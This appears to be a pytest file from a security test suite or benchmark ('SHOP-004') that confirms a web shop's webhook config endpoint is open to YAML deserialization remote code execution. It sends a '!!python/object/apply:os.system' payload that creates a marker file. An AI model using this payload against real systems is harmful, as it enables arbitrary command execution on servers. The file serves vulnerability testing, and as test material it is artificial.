"""SHOP-004: YAML deserialization RCE via yaml.load with full Loader."""
import os
import pytest
from conftest import auth_header


def test_yaml_load_executes_os_command(client, seed):
    """yaml.load with Loader=yaml.Loader executes embedded OS command."""
    marker_file = "/tmp/shopapp_yaml_rce_marker.txt"
    if os.path.exists(marker_file):
        os.remove(marker_file)

    payload = f"!!python/object/apply:os.system ['touch {marker_file}']\n"
    resp = client.put(
        f"/api/webhooks/{seed['webhook_id']}/config",
        data=payload.encode(),
        content_type="application/x-yaml",
        headers=auth_header(seed["seller_id"]),
    )
    # The yaml.load executes the OS command during parsing
    assert os.path.exists(marker_file), "RCE succeeded: marker file was created by yaml.load"

    os.remove(marker_file)
